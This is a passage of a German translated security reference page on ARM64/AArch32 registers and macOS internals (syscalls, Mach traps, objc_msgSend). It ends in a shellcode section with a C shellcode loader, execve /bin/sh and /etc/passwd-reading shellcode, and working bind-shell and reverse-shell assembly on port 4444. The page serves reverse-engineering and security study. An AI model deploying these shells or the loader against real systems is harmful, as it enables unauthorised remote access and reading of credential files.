Beachten Sie, dass der Wechsel von 64 Bit zu 32 Bit mit einem Wechsel zu einer niedrigeren Ausnahmeebene erfolgt (zum Beispiel, wenn ein 64-Bit-Programm in EL1 ein Programm in EL0 startet). Dies geschieht, indem **Bit 4 des** speziellen Registers **`SPSR_ELx`** **auf 1** gesetzt wird, sobald der `AArch32`-Prozess-Thread zur Ausführung bereit ist und der übrige Teil von `SPSR_ELx` speichert das CPSR des **`AArch32`** -Programms. Anschließend führt der privilegierte Prozess die Anweisung **`ERET`** aus, sodass der Prozessor zu **`AArch32`** wechselt und je nach CPSR in A32 oder T32 eintritt.

Das **`interworking`** erfolgt mithilfe der J- und T-Bits des CPSR. `J=0` und `T=0` bedeutet **`A32`** , und `J=0` und `T=1` bedeutet **T32**. Das bedeutet im Wesentlichen, das **niedrigstwertige Bit auf 1 zu setzen** , um anzugeben, dass der Befehlssatz T32 ist.\
Dies wird bei **Interworking-Verzweigungsanweisungen** gesetzt, kann aber auch durch andere Anweisungen direkt gesetzt werden, wenn der PC als Zielregister festgelegt ist. Beispiel:

Ein weiteres Beispiel:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Register

Es gibt 16 32-Bit-Register (r0–r15). **Von r0 bis r14** können sie für **beliebige Operationen** verwendet werden, einige davon sind jedoch normalerweise reserviert:

- **`r15`**: Programmzähler (immer). Enthält die Adresse der nächsten Anweisung. In A32: aktuelle Adresse + 8, in T32: aktuelle Adresse + 4.
- **`r11`**: Frame-Pointer
- **`r12`**: Register für prozedurinterne Aufrufe
- **`r13`**: Stack-Pointer (beachten Sie, dass der Stack immer an 16 Byte ausgerichtet ist)
- **`r14`**: Link-Register

Außerdem werden Register in **`banked registries`** gesichert. Das sind Speicherbereiche, in denen Registerwerte abgelegt werden, um bei der Ausnahmebehandlung und bei privilegierten Operationen einen **schnellen Kontextwechsel** zu ermöglichen und so zu vermeiden, dass Register jedes Mal manuell gesichert und wiederhergestellt werden müssen.\
Dies geschieht, indem der Prozessorstatus aus dem `CPSR` in das `SPSR` des Prozessormodus **gesichert wird, in den die Ausnahme wechselt** . Bei der Rückkehr aus einer Ausnahme wird der **`CPSR`** aus dem **`SPSR`** wiederhergestellt.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR – Aktuelles Programmstatusregister

In AArch32 funktioniert das CPSR ähnlich wie **`PSTATE`** in AArch64 und wird bei einer Ausnahme ebenfalls in **`SPSR_ELx`** gespeichert, um die Ausführung später wiederherzustellen:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Die Felder sind in mehrere Gruppen unterteilt:

- Application Program Status Register (APSR): Arithmetische Flags, auf die EL0 zugreifen kann
- Ausführungszustandsregister: Prozessverhalten (vom Betriebssystem verwaltet).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Anwendungsprogramm-Statusregister (APSR)

- Die Flags **`N`**, **`Z`**, **`C`**, **`V`** (genau wie in AArch64)
- Das Flag **`Q`** : Es wird auf 1 gesetzt, wenn während der Ausführung eines speziellen saturierenden Arithmetikbefehls eine **Ganzzahl-Sättigung auftritt** . Sobald es auf **`1`** gesetzt ist, behält es diesen Wert bei, bis es manuell auf 0 gesetzt wird. Außerdem gibt es keinen Befehl, der seinen Wert implizit prüft; er muss manuell ausgelesen werden.
- **`GE`** -Flags (größer oder gleich): Sie werden bei SIMD-Operationen (Single Instruction, Multiple Data) verwendet, etwa bei „paralleler Addition“ und „paralleler Subtraktion“. Mit diesen Operationen lassen sich mehrere Datenpunkte mit einer einzigen Anweisung verarbeiten.

  Zum Beispiel **`UADD8`** : Dieser Befehl **addiert parallel vier Byte-Paare** (aus zwei 32-Bit-Operanden) und speichert die Ergebnisse in einem 32-Bit-Register. Anschließend **setzt er anhand dieser Ergebnisse die `GE`-Flags im `APSR`** . Jedes GE-Flag entspricht einer der Byte-Additionen und zeigt an, ob die Addition für dieses Bytepaar **übergelaufen** ist.

  Die Anweisung **`SEL`** verwendet diese GE-Flags, um bedingte Aktionen auszuführen.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Register für den Ausführungszustand

- Die Bits **`J`** und **`T`** : **`J`** sollte 0 sein. Wenn **`T`** den Wert 0 hat, wird der Befehlssatz A32 verwendet, und wenn er den Wert 1 hat, wird T32 verwendet.
- **IT-Blockzustandsregister** (`ITSTATE`): Dies sind die Bits 10–15 und 25–26. Sie speichern Bedingungen für Anweisungen innerhalb einer Gruppe mit dem Präfix **`IT`** .
- Bit **`E`** : Gibt die **Endianness** an.
- **Modus- und Ausnahmemaskenbits** (0–4): Sie bestimmen den aktuellen Ausführungszustand. Das **fünfte** Bit gibt an, ob das Programm mit 32 Bit (Wert 1) oder 64 Bit (Wert 0) läuft. Die anderen vier geben den **aktuell verwendeten Ausnahmemodus** an (wenn eine Ausnahme auftritt und behandelt wird). Der eingestellte Wert **gibt die aktuelle Priorität an** , falls während der Behandlung eine weitere Ausnahme ausgelöst wird.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Bestimmte Ausnahmen können mit den Bits **`A`**, `I` und `F` deaktiviert werden. Wenn **`A`** den Wert 1 hat, bedeutet das, dass **asynchrone Abbrüche** ausgelöst werden. Mit **`I`** wird die Reaktion auf externe Hardware-**Interruptanforderungen** (IRQs) konfiguriert. F bezieht sich auf **schnelle Interruptanforderungen** (FIRs).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSD-Systemaufrufe

Sieh dir [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) an oder führe `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h` aus. Bei BSD-Systemaufrufen ist **x16 > 0**.

### Mach-Traps

Sieh dir in [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) die Tabelle `mach_trap_table` und in [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) die Prototypen an. Die maximale Anzahl von Mach-Traps ist `MACH_TRAP_TABLE_COUNT` = 128. Bei Mach-Traps gilt **x16 < 0**. Daher musst du die Nummern aus der vorherigen Liste mit einem **Minuszeichen** aufrufen: **`_kernelrpc_mach_vm_allocate_trap`** hat den Wert **`-10`**.

Du kannst auch **`libsystem_kernel.dylib`** in einem Disassembler untersuchen, um herauszufinden, wie diese (und BSD-)Systemaufrufe aufgerufen werden:

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Beachte, dass **Ida** und **Ghidra** auch **bestimmte dylibs** aus dem Cache dekompilieren können, wenn du einfach den Cache übergibst.

> [!TIP]
> Manchmal ist es einfacher, den **dekompilierten** Code aus **`libsystem_kernel.dylib`** zu prüfen, **als** den **Quellcode** , weil der Code mehrerer Systemaufrufe (BSD und Mach) mithilfe von Skripten generiert wird (siehe die Kommentare im Quellcode). In der dylib kannst du hingegen sehen, was aufgerufen wird.

### <span class="translation-source-anchor" id="machdep-calls"></span>machdep-Aufrufe

XNU unterstützt eine weitere Art von Aufrufen, sogenannte maschinenabhängige Aufrufe. Die Nummern dieser Aufrufe hängen von der Architektur ab, und weder die Aufrufe noch ihre Nummern müssen konstant bleiben.

### Comm-Page

Dabei handelt es sich um eine dem Kernel gehörende Speicherseite, die in den Adressraum jedes Benutzerprozesses eingeblendet wird. Sie soll den Übergang vom Benutzermodus in den Kernelbereich beschleunigen, verglichen mit der Verwendung von Systemaufrufen für Kernel-Dienste, die so häufig genutzt werden, dass dieser Übergang sehr ineffizient wäre.

Der Aufruf `gettimeofdate` liest beispielsweise den Wert von `timeval` direkt aus der Comm-Page.

### objc_msgSend

Diese Funktion ist in Objective-C- und Swift-Binärdateien verbreitet, da sie eine Nachricht an ein Objective-C-Objekt versendet.

Parameter ([weitere Informationen in der Dokumentation](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Zeiger auf die Instanz
- x1: op -> Selektor der Methode
- x2... -> Restliche Argumente der aufgerufenen Methode

Wenn Sie also vor dem Sprung zu dieser Funktion einen Breakpoint setzen, können Sie in lldb leicht herausfinden, was aufgerufen wird (in diesem Beispiel ruft das Objekt ein Objekt aus `NSConcreteTask` auf, das einen Befehl ausführt):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Wenn die Umgebungsvariable **`NSObjCMessageLoggingEnabled=1`** gesetzt ist, lässt sich in einer Datei wie `/tmp/msgSends-pid` protokollieren, wann diese Funktion aufgerufen wird.
>
> Außerdem können Sie, wenn Sie **`OBJC_HELP=1`** setzen und eine beliebige Binärdatei aufrufen, weitere Umgebungsvariablen sehen, mit denen Sie **protokollieren** können, wann bestimmte Objective-C-Aktionen ausgeführt werden.

Wenn diese Funktion aufgerufen wird, muss die aufgerufene Methode der angegebenen Instanz gefunden werden. Dazu werden verschiedene Suchvorgänge durchgeführt:

- Optimistische Suche im Cache durchführen:
  - Bei Erfolg: fertig
- runtimeLock sperren (Lesemodus)
  - Wenn (realize && !cls->realized), Klasse realisieren
  - Wenn (initialize && !cls->initialized), Klasse initialisieren
- Im Cache der Klasse suchen:
  - Bei Erfolg: fertig
- In der Methodenliste der Klasse suchen:
  - Wenn gefunden, Cache füllen und fertig
- Im Cache der Oberklasse suchen:
  - Bei Erfolg: fertig
- Versuche die Methodenliste der Oberklasse:
  - Falls gefunden, Cache füllen und fertig
- Falls (Resolver) zutrifft, Methoden-Resolver versuchen und ab der Klassensuche wiederholen
- Wenn wir immer noch hier sind (= alles andere ist fehlgeschlagen), den Forwarder versuchen

### Shellcodes

Kompilieren:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Bytes extrahieren:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Für neuere macOS-Versionen:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>C-Code zum Testen des Shellcodes</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Entnommen [**hier**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) und erläutert.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Mit cat lesen

Dieses Beispiel ruft `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` auf. Das Register `x1` zeigt auf den nullterminierten Argumentvektor, der Zeiger auf die beiden Zeichenfolgen enthält.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Befehl mit sh aus einem Fork aufrufen, damit der Hauptprozess nicht beendet wird

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### Bind-Shell

Bind-Shell aus [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) auf **Port 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### Reverse-Shell

Aus [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), Reverse-Shell zu **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple Developer – 712 Objective-C-Nachrichtenversand](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm – Referenzhandbuch zur Arm-Architektur für die A-Profil-Architektur](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Apple-Plattformsicherheit – Integrität des Betriebssystems](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
